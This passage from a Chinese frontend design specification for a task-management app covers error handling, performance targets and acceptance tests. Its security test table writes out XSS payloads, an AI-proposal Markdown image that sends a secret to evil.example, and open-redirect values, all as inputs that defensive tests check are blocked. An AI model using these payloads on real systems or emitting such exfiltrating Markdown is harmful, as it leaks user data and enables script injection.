| `tpl_00000000000000000005` | `team` | `销售商务` | 大客户季度业务复盘、续约报价与回款跟进流程 |
| `tpl_00000000000000000006` | `team` | `人事行政` | 新员工入职首周设备开通、制度培训与导师带教单 |
| `tpl_00000000000000000007` | `team` | `客户成功` | 线上重点客户紧急客诉 2 小时响应与根因复盘单 |
| `tpl_00000000000000000008` | `team` | `团队主管` | 团队晨会 15 分钟公共收件箱分诊与受阻协同清障 |
| `tpl_00000000000000000009` | `team` | `售前交付` | 政企招投标标书资质核验、签章与封标递交检查表 |
| `tpl_00000000000000000010` | `team` | `电商运营` | 店铺周度动销率复盘、临期清仓与安全库存补货单 |
| `tpl_00000000000000000011` | `private` | `个人效能` | 晨间 10 分钟收件箱清空与今日三件要事时间规划 |
| `tpl_00000000000000000012` | `private` | `个人效能` | 周五下午工作收尾清零、待跟进盘点与下周重点预排 |
| `tpl_00000000000000000013` | `private` | `产品经理` | 用户深度访谈邀约、提纲准备、纪要整理与需求提炼 |
| `tpl_00000000000000000014` | `team` | `内容编辑` | 公众号与新媒体推文事实核查、版权排雷与三校一审 |
| `tpl_00000000000000000015` | `team` | `行政后勤` | 季度固定资产盘点、机房用电与消防安全例行巡检 |
| `tpl_00000000000000000016` | `private` | `独立顾问` | 咨询项目阶段交付物确认单签署、开票与回款跟进 |

---

## 8. 错误码与故障处理

`UI` 模块自身不定义独立后端错误码前缀，而是统一拦截并消费《03》§5 与 `D01~D08` 冻结的后端错误码及网络/WebSocket 状态码：

| HTTP / WS 状态 | 后端冻结错误码 (`error.code`) | `details.reason` 典型值 | 前端统一拦截行为与用户恢复交互 | 客户端是否自动重试 |
| :---: | :--- | :--- | :--- | :---: |
| **HTTP `401`** | `TKG_AUTH_UNAUTHORIZED` | `SESSION_EXPIRED` / `SESSION_MISSING` | 清空内存 Store 与 `csrfToken`；`cloud` 模式切至 `SsoLoginGate`（携带经 `sanitizeInternalNextUrl` 校验的安全站内 `next`）。 | 否 |
| **HTTP `402`** | `TKG_AI_INSUFFICIENT_CREDITS` | `UPSTREAM_402_INSUFFICIENT_BALANCE` | **零吞没原样响应**：展开 `.tk-ai-panel` 琥珀色充值卡（`https://tokeny-ai.com/membership`），刷新顶栏积分为 `0`，**完整保留输入文本与粘贴的截图预览草稿**，监听 `visibilitychange` 归来自动刷余额解锁。 | 否（充值归来自动解锁） |
| **HTTP `403`** | `TKG_AUTH_INSUFFICIENT_SCOPE` | `INSUFFICIENT_WORKSPACE_ROLE` | 若由乐观写触发，立即回滚本地乐观快照，轻提示“当前角色权限不足，无法执行此修改”。 | 否 |
| **HTTP `403`** | `TKG_AUTH_CSRF_INVALID` | `CSRF_TOKEN_MISMATCH` | 静默调用 1 次 `GET /api/v1/auth/bootstrap` 刷新内存 `csrfToken`；若会话仍有效则提示用户重新点击提交。 | 刷新令牌 1 次 |
| **HTTP `403`** | `TKG_AI_BYOK_DISABLED` / `TKG_AUTH_LOCAL_DISABLED` | `CLOUD_MANAGED_GATEWAY_ONLY` | `cloud` 模式下 UI 已物理卸载对应入口；手工触发时提示统一使用 Tokeny 账号与积分体系。 | 否 |
| **HTTP `404`** | `TKG_TASK_NOT_FOUND` | `RESOURCE_NOT_FOUND_OR_PRIVATE` | 从本地归一化 Store 清理陈旧实体引用；深链失效时温和引导返回 `/workspace`。 | 否 |
| **HTTP `409`** | `TKG_TASK_REMOTE_READONLY` / `TKG_BRIDGE_REMOTE_SUMMARY_READONLY` | `REMOTE_TASK_PROMOTED_TO_SUMMARY` | 回滚状态修改，将该任务 `remoteReadonlyState` 刷新为 `remote_summary_readonly` 锁标，提示已在序格转为汇总节点。 | 否 |
| **HTTP `409`** | `TKG_TASK_REV_CONFLICT` | `ROW_REV_MISMATCH` | 自动静默拉取最新 `/snapshot` 合并刷新实体状态，不打断用户当前焦点。 | 是（自动重同步 1 次） |
| **HTTP `409`** | `TKG_COLLAB_UNDO_STALE_CONFLICT` / `TKG_COLLAB_UNDO_STACK_EMPTY` | `TARGET_MODIFIED_BY_PEER` / `NO_MORE_UNDO_STEPS` | `STALE_CONFLICT` 时保护他人最新修改并同步该条最新真值；`STACK_EMPTY` 时置灰顶栏撤销按钮。 | 否 |
| **HTTP `422`** | `TKG_COLLAB_HLC_DRIFT_EXCEEDED` | `CLIENT_CLOCK_AHEAD_OVER_60S` | 读取错误详情返回的 `serverTimeMs` 更新 `store.clockOffsetMs = serverTimeMs - Date.now()`，重算离线队列十进制 HLC 后自动重放。 | 是（校准时钟重放 1 次） |
| **HTTP `428`** | `TKG_AUTH_CONFIRM_REQUIRED` | `MISSING_L3_CONFIRM_TOKEN` | 弹出 `.tk-modal-backdrop > .tk-modal-card` 二次确认框，向 `POST /api/v1/auth/confirm-tokens` 申领单次 `tkg_cfm_...` 后自动续发原请求。 | 否（需人工确认） |
| **HTTP `429`** | `TKG_GOV_RATE_LIMITED` / `TKG_GOV_QUOTA_*_EXCEEDED` | `SLIDING_WINDOW_EXCEEDED` / `MAX_*_REACHED` | 回滚乐观新增；限流按 `Retry-After` 倒计时提示，配额触顶时展示水位与一键归档已完成任务引导。 | 否 |
| **WS `4401` / `4403`** | WebSocket 权限吊销关闭帧 | `SESSION_REVOKED` / `MEMBER_OFFBOARDED` | **严禁指数退避重连**！`4401` 跳 `SsoLoginGate`；`4403` `< 50 ms` 销毁该空间内存 Store 并退回 `/workspace` 默认空间。 | 严禁重连 |
| **Network Error / `502/503`** | 浏览器断网或瞬时网关抖动 | `NETWORK_OFFLINE` | 顶栏 `.tk-status-dot` 变 `.dirty` 琥珀色，底栏显示 `离线编辑中 · 待同步 N 项`，`L1` 变更入 `offlineQueue`，恢复在线后调 `POST .../sync/mutations` 批量合并。 | 是（指数退避 `1s..16s` + 抖动） |

---

## 9. 性能目标、容量预算与可观测性

### 9.1 前端量化性能指标与体积预算

| 指标项 | 目标阈值（硬门禁） | 工程保障手段 |
| :--- | :---: | :--- |
| **前端生产静态包总体积（Gzip）** | **`≤ 210 KB`**（未压缩 `< 680 KB`） | 零重型 UI 库、零 FullCalendar/Monaco、按路由懒加载 `LandingPage` 与 `panels/*`、Lucide 图标按需 Tree-Shaking。 |
| **双语快录单次按键词法染色耗时** | **`P50 < 0.15 ms` · `P99 < 0.80 ms`** | 单遍 `O(N)` 扫描 + `2,000` 字符硬截断，零正则回溯，零网络往返。 |
| **`2,000` 任务 + 14 天时间块列式快照解包** | **`P95 < 12 ms`** | `strings[]` 字典下标 O(1) 映射直建扁平 `Record<string, TaskVM>`，十进制 HLC 原样字符串持有、按需 `BigInt` 比较。 |
| **四视图切换与全虚拟化滚动帧率** | **切换 `P95 < 16 ms` · 滚动 `60 FPS`** | 视图 2 采用任务+展开检查项扁平同高虚拟行；视图 1 待排池、视图 3 象限、视图 4 泳道 `> 80` 条全启用定高虚拟窗口。 |
| **`15m` 时间轴跨日/同日连续拖拽帧率** | **稳定 `60 FPS`（单帧 `< 2.5 ms`）** | `requestAnimationFrame` 节流 + `O(K log K)` 局部冲突分栏 + `useSyncExternalStore` 选择器隔离非受影响日期列重渲染。 |
| **单标签页常驻 JS Heap 内存** | **`< 35 MiB`**（满载 `2,000` 任务） | 撤销栈委托服务端 `D04` 仅持轻量游标；截图发送成功或手动移除后及时 `revokeObjectURL`。 |

### 9.2 客户端状态反馈规范（严禁生产环境暴露炫技 HUD）
- **严禁渲染性能自嗨悬浮层**：生产界面（含 `/` 宣传页、`/workspace` 与 `/editor`）严禁展示 `FPS 计数器`、`解析耗时 0.02ms Toast`、`JS Heap MB` 或 `HLC 时钟数字`。
- **清爽可感知的业务状态指示**：连接健康度、同步状态与每日专注负荷统一收敛在 `48px` 顶栏的 `6×6px` `.tk-status-dot` 与 `28px` `.tk-editor-footer` 左侧单行省略状态文案中。

---

## 10. 测试要点与验收用例矩阵

### 10.1 功能与像素级同构验收用例（`T-01 ~ T-10`）

| 用例编号 | 测试场景 | 自动化执行步骤 | 量化通过断言（Pass Criteria） |
| :---: | :--- | :--- | :--- |
| **T-01** | **三级页面 Tokeny 壳层几何尺寸与标准 `.tk-*` 类断言** | Playwright 在 `1440×900` 视口访问 `/`、`/workspace`、`/editor` 并展开 `.tk-ai-panel` 及任一 `.tk-modal-card`，测量 DOM。 | `.tk-lp-header.height === 64`（含 `.tk-lp-header-inner`）；`.tk-ws-shell` 下 `.tk-ws-rail.width === 240`、`.tk-ws-rail-hdr.height === 56` 与 `.tk-ws-topbar.height === 56` `bottom` 差值 `=== 0px`、`.tk-ws-rail-footer.height === 40`；`.tk-editor-topbar.height === 48`、`.tk-editor-footer.height === 28`、`.tk-ai-panel.width === 380`、`.tk-credits-pill.height === 32`、`.tk-user-pill.height === 32`；全仓未在 `tokeny-shell.css` 注册的非标 `.tk-*` 类出现次数 `=== 0`。 |
| **T-02** | **操作台顶栏左/右槽位顺序、返回按钮纯净度与铁律 4 同源复用** | 检查 `/editor` `.tk-editor-topbar` 子树；对比 `/workspace` 侧栏栏目与 `/editor` `工具 ▾` 打开的面板实例。 | `.tk-back-ws-btn` `textContent.trim() === "工作台"` 且仅 1 个 `svg`；顶栏裸露控件总数 `<= 9`；右区严格为 `工具 → 导出 → AI 助手 → 竖线 → 积分 → 头像`；`工具 ▾` 打开的序格/模板/密钥/成员弹窗与 `/workspace` 挂载同一 React 组件引用。 |
| **T-03** | **九宫格切换器、`SsoLoginGate` `440px` 卡片与宣传页页脚** | 未登录态访问 `cloud` `/workspace` 检查 `SsoLoginGate`；点击三级页 `TokenyAppSwitcher`。 | `SsoLoginGate` 卡片 `width <= 440`、`borderRadius === "16px"`、主按钮高 `44px`；九宫格含 `事格 TaskGrid`（`当前`）及兄弟 5 站与底部 `https://tokeny-ai.com/membership`。 |
| **T-04** | **与 `D03` 100% 同构的双语无空格快录染色与优先级消歧** | 在快录框输入 `下周三下午3点半跟法务过年度框架合同 ~1.5h !紧急 #商务 @李娜` 并按 `Enter`。 | 实时渲染 `datetime` (`下周三下午3点半`)、`duration` (`90m`)、`priority` (**`P2`**，严格对齐 `!紧急 -> p2`)、`tag` (`#商务`)、`assignee` (`@李娜`) 5 枚胶囊；干净标题为 `跟法务过年度框架合同`。 |
| **T-05** | **`15m` 时间块 `8px` 阈值、周视图跨日 `PATCH`、待排池拖入 `POST` 与 `viewer` 禁拖** | ① 移动 `5px` 松手；② 周视图将周二时间块横向拖至周四并下移 2 槽松手；③ 从左待排池拖入周三 `10:00` 松手；④ 切 `viewer` 角色尝试拖拽。 | ① 不发请求；② 发 1 次 `PATCH .../timeblocks/:id`（含 `X-CSRF-Token` 与新 `dayYmd`）；③ 发 1 次 `POST .../timeblocks`；④ `viewer` 角色拖拽 0 位移、0 请求。 |
| **T-06** | **重叠时间块自动并列分栏无遮挡** | 在同一天创建 `09:00–10:00`、`09:30–10:30`、`10:00–11:00` 三个时间块。 | 前两块自动平分 `50%` 列宽（`col 0/2`, `col 1/2`），第 3 块复用空闲第 `0` 列，三张卡片标题与拉伸热区 100% 可独立点击。 |
| **T-07** | **四视图共享 Store 与展开微步骤扁平虚拟滚动零重叠** | 在 `清单与分诊` 同时展开 20 个各含 30 条检查项的任务快速滚动，再按 `1/3/4` 切其他三视图。 | 所有 `ChecklistItem` 虚拟子行 `getBoundingClientRect()` 严格单调不重叠，DOM 行数 `< 80`，视图切换 `< 16 ms` 零额外 GET。 |
| **T-08** | **`1280×720` 窄屏 CJK 顶栏 `≤ 1190px` 与展开 `380px` AI 面板自适应** | 设视口 `1280×720`、用户昵称为 12 个汉字、空间标题 20 个汉字，展开左树后再点 `AI 助手`。 | 分段胶囊自动切为 `时间块 \| 清单 \| 四象限 \| 看板`，昵称 `88px` 省略、标题框 `112px` 省略，顶栏内容总宽 `<= 1190px` 不换行；左树自动收起，`.tk-ai-panel` 宽精确 `380px`，`scrollWidth <= 1280`。 |
| **T-09** | **MCP 提案深链 `?workspaceId=&proposalId=` 自动展开聚焦与核销** | 访问 `/editor?workspaceId=wsp_01jex8k9n8v0w2x4y6z8&proposalId=prp_01jexd55x2y3z4a5b6c7`。 | 自动加载对应空间、展开右侧 `380px` `.tk-ai-panel` 并将目标 `pending` 提案卡片滚动高亮至可视区，点击「确认应用」发 `POST .../apply` 成功落库。 |
| **T-10** | **同源 `D02` 16 套本土 SOP 模板预览与一键套用** | 在 `/workspace` 打开 `SOP 模板中心`，选择 **`生产环境版本上线前验证、灰度与回滚巡检单`** (`tpl_00000000000000000003`) 一键启用。 | 调用 `POST .../templates/tpl_00000000000000000003/instantiate` 生成 `5` 项任务与 `17` 步扁平检查项并跳转 `/editor/:listId`，文案 0 黑话。 |

### 10.2 安全、隐私与反黑话合规验收用例（`X-01 ~ X-08`）

| 用例编号 | 攻击 / 违规面 | 验证方法 | 强制拦截断言（Pass Criteria） |
| :---: | :--- | :--- | :--- |
| **X-01** | **`@sso.tokeny.local` 合成邮箱裸露检测** | Mock 成员接口边缘返回 `tokeny-9021@sso.tokeny.local`，遍历检查顶栏用户菜单、成员列表、指派选择器与离职交接框。 | 全页 `document.body.innerText` 及 `/api/v1/auth/bootstrap` 渲染结果包含 `@sso.tokeny.local` 次数 **`=== 0`**，统一展示 `Tokeny 统一账号`。 |
| **X-02** | **`cloud` 模式本地残留与冲突开源协议角标检测** | 以 `mode: "cloud", ssoEnabled: true` 启动，检查 `/` 页脚、所有设置面板及 Network 请求。 | 0 个 BYOK 输入框、0 处 `SQLite` 字样、0 次 `127.0.0.1` 请求、宣传页页脚 **`Apache-2.0 (No-SaaS)` 出现次数 `=== 0`**。 |
| **X-03** | **全仓 UI（含宣传页 Hero）与 16 套模板技术黑话正则门禁** | 对 `web/src/**/*.{ts,tsx}` 用户文案与 16 套模板运行 §7.2 完整黑名单正则扫描。 | 跑分自夸词（`< 25 μs`、`< 1.2 ms`、`≤ 19 MiB`）与底层技术词命中数 **`=== 0`**。 |
| **X-04** | **HTTP `402` 零静默降级、保留粘贴截图草稿与归来自动恢复** | 粘贴 1 张 `1 MiB` PNG 截图并输入说明，Mock `POST .../ai/chaos-extract` 返 `402`；随后 Mock `/api/v1/ai/quota` 返 `100` 分并触发页面 `visibilitychange`。 | `402` 时 0 假离线回答、弹出琥珀色充值卡（`https://tokeny-ai.com/membership`）、**截图缩略预览依然清晰有效（未提前 `revokeObjectURL`）**；切回标签页后自动刷出 `100` 分解除锁定，点发送一次成功。 |
| **X-05** | **全写接口 `X-CSRF-Token` 注入与跨账号 `localStorage` 隔离** | 抓包检验全部 `POST/PATCH/DELETE` 请求头；账号 `usr_A` 留快录草稿登出后切 `usr_B`。 | 100% 写请求携带非空 `X-CSRF-Token`，且 `window.localStorage` 中不含 `csrfToken`；`usr_B` 读不到 `tkg:u:usr_A:*` 任何数据。 |
| **X-06** | **个人私密任务拖入团队清单强制走 `publish-to-team`** | 将 `个人收集箱`（`private`）任务拖至 `团队清单`（`team`）：① 点取消；② 再次拖入点确认公开。 | ① 0 网络请求，原位保留；② 发起专用 **`POST .../tasks/:id/publish-to-team`**（绝非普通静默 `PATCH`）。 |
| **X-07** | **XSS 注入与提案 Markdown 外部图片数据外带阻断** | 构造标题 `<img src=x onerror=alert(1)>`、备注 `[点](javascript:alert(2))`、AI 提案含 `![leak](https://evil.example/exfil?q=secret)` 渲染。 | `window.alert` `=== 0`；浏览器对 `evil.example` 发起的图片网络请求数 **`=== 0`**。 |
| **X-08** | **`next` 参数开放重定向钓鱼拦截与合法深链放行** | 分别传入 `?next=//evil.com`、`?next=/\evil.com` 与 `?next=/editor?workspaceId=wsp_01jex8k9n8v0w2x4y6z8&proposalId=prp_01jexd55x2y3z4a5b6c7&evil=1`。 | 前两者强制回退为 `/workspace`；第三者精确净化为 `/editor?workspaceId=wsp_01jex8k9n8v0w2x4y6z8&proposalId=prp_01jexd55x2y3z4a5b6c7`（剥离 `evil` 参数）。 |

### 10.3 并发、弱网与极端边界验收用例（`C-01 ~ C-06`）

| 用例编号 | 极端 / 并发场景 | 复现步骤 | 收敛与稳定性断言（Pass Criteria） |
| :---: | :--- | :--- | :--- |
| **C-01** | **高频连续跨日拖拽 30 次松手单步合并与服务端因果 `Ctrl+Z`** | 周视图按住时间块横纵滑动 30 次松手，按 1 次 `Ctrl+Z`；再模拟同事已改写该块后按 `Ctrl+Z`。 | 滑动期间请求数 `=== 0`，松手 `PATCH` 请求 `=== 1`；首次 `Ctrl+Z` 调 `/history/undo` 一步归回原位；同事并发改写后 `/history/undo` 返 `409 TKG_COLLAB_UNDO_STALE_CONFLICT` 前端保护最新值不覆盖。 |
| **C-02** | **本地拖拽途中并发收到同伴 WebSocket 增量帧** | 用户 A 按住 `tbk_1` 拖动未松手时，WS 推送同伴 B 修改 `tki_2` 的 `delta_batch`（十进制 `hlcStr`）。 | `tki_2` 背景实时更新，用户 A 手头 `tbk_1` 指针捕获与幽灵预览块零闪退零跳变。 |
| **C-03** | **满载 `2,000` 任务集中在单一看板列 / 单一象限全虚拟化压力** | 注入 `2,000` 条同处 `todo` + `p1` 的列式快照，在四视图快速滚动切换。 | 快照解包 `< 12 ms`，四视图活跃卡片 DOM 节点数均 `< 100`，主线程无 `> 50 ms` Long Task。 |
| **C-04** | **离线修改遇到客户端系统时钟超前 `> 60s` 自校准重放** | 将客户端本地时间拨快 5 分钟后离线改任务，恢复联网触发 `POST .../sync/mutations`。 | 首次收到 `422 TKG_COLLAB_HLC_DRIFT_EXCEEDED` 后自动按 `serverTimeMs` 校准 `clockOffsetMs` 并重算十进制 `fieldHlc` 重试成功，数据零丢失。 |
| **C-05** | **员工被执行离职交接瞬间收到 WS `4403` 实时踢出** | 被交接员工停留在团队空间 `/editor/:wspId`，管理员提交离职交接事务。 | 收到 WS `4403` (`MEMBER_OFFBOARDED`) 后 `< 100 ms` 停止重连、销毁该空间内存 Store 并退回 `/workspace` 个人空间。 |
| **C-06** | **快录框一次性粘贴 `100,000` 字符超长文本防卡死** | 向双语快录框一次性粘贴 `100 KB` 随机中英混合文本。 | `tokenizeQuickInput` 在 `2,000` 字符处 `O(1)` 截断，解析 `< 1.5 ms`，UI 零冻结并引导使用右侧 AI 助手拆解长聊天记录。 |

---

## 11. 缺口收口、假设与待定事项（G / Q 追踪表）

### 11.1 已收口契约对齐项（`G1 – G6`）

| 编号 | 早期潜在歧义点 / R-P2 检出缝隙 | 最终收口裁决（已与《02》《03 v1.1.0》《05》及 `D01~D08` 100% 逐字节对齐） |
| :---: | :--- | :--- |
| **G1** | Go 后端 64-bit HLC 与 96 槽位图在浏览器 JS `Number`（53-bit 安全整数 / 32-bit 位运算）下的精度截断问题。 | ① HLC 全链路统一为**十进制 64-bit 整数字符串 `hlcStr`**，前端用原生 `BigInt(hlcStr)` 比较与移位；② 单日 96 槽位图采用定长 `readonly [number, number, number]` `3×Uint32` 元组。 |
| **G2** | 自举接口路径、CSRF 传递、时间块更新动词、AI 流式路径与撤销接口的跨文档一致性。 | 100% 锁定：`GET /api/v1/auth/bootstrap` + 全写接口 `X-CSRF-Token`；时间块更新用 `PATCH` + 新建用 `POST`；积分查 `GET /api/v1/ai/quota`；AI 调用 `D06` 4 大独立端点；撤销走 `D04` `POST .../history/undo\|redo`。 |
| **G3** | `1280×720` 紧凑笔记本视口下 CJK 中文顶栏 9 控件与长昵称容易超过 `1280px` 引发换行错位。 | 昵称锁死 `max-width: 88px` 省略；`< 1360px` 时标题框收紧 `112px` 且分段胶囊切换为 `时间块 \| 清单 \| 四象限 \| 看板`，使顶栏总宽严格 `≤ 1190px`。 |
| **G4** | `/workspace` 独立栏目与 `/editor` 顶栏 `工具 ▾` 弹窗若各写一套组件会违反反冗余铁律 4。 | 物理抽离 `web/src/panels/*` 四大业务面板组件，工作台栏目与操作台弹窗 100% 挂载同一组件实例与同一 Store Action。 |
| **G5** | 内置 16 套 SOP 模板名称跨文档同源与宣传页跑分黑话清零。 | §7.2 模板目录逐字复用 `D02` §4.3 `tpl_00000000000000000001..16`；宣传页 Hero 与全站 UI 彻底禁绝 `< 25 μs` 等跑分角标并纳入 CI 正则门禁。 |
| **G6** | 群聊粘贴截图后若恰逢积分 `402` 不足，提前释放 Blob 会迫使用户充值后重新截图上传。 | 锁死生命周期：`402` 态 100% 保留文本与截图预览 Blob，配合 `visibilitychange` 充值切回标签页自动重刷积分无缝重发。 |

### 11.2 待实机打磨与后续迭代观察项（`Q-1 – Q-3`）

| 编号 | 待验证主题 | 验证阶段与回退预案 |
| :---: | :--- | :--- |
| **Q-1** | 触屏平板设备在 `15m` 时间轴上垂直滚动与拖拽时间块的触控手感区分。 | M3 实机测试：对 `pointerType === 'touch'` 分支启用 `220 ms` 长按激活（`touch-action: pan-y` 直至激活态切换），鼠标 `pointerType === 'mouse'` 保持零延迟 `8px` 即时拖拽。 |
| **Q-2** | 团队大空间（20 名成员）在「查找共同空闲会议时段」面板中的直观呈现。 | M3 实现：直接消费后端 `D03` `POST .../sched/team-free-slots` 返回的脱敏 `FreeSlotWindow[]`，渲染清爽绿色可点击 `30m/60m` 推荐时段胶囊，零成员私密日程暴露。 |
| **Q-3** | 高清视网膜屏下深色宣传页页脚与亮色主舞台交界处的视觉过渡。 | M4 实机截图走查：严格采用 `tokeny-shell.css` 预设的 `#090d16` 与 `rgba(255,255,255,0.08)` 顶边线，确保与光格、墨格、序格、绘界 100% 像素同构。 |
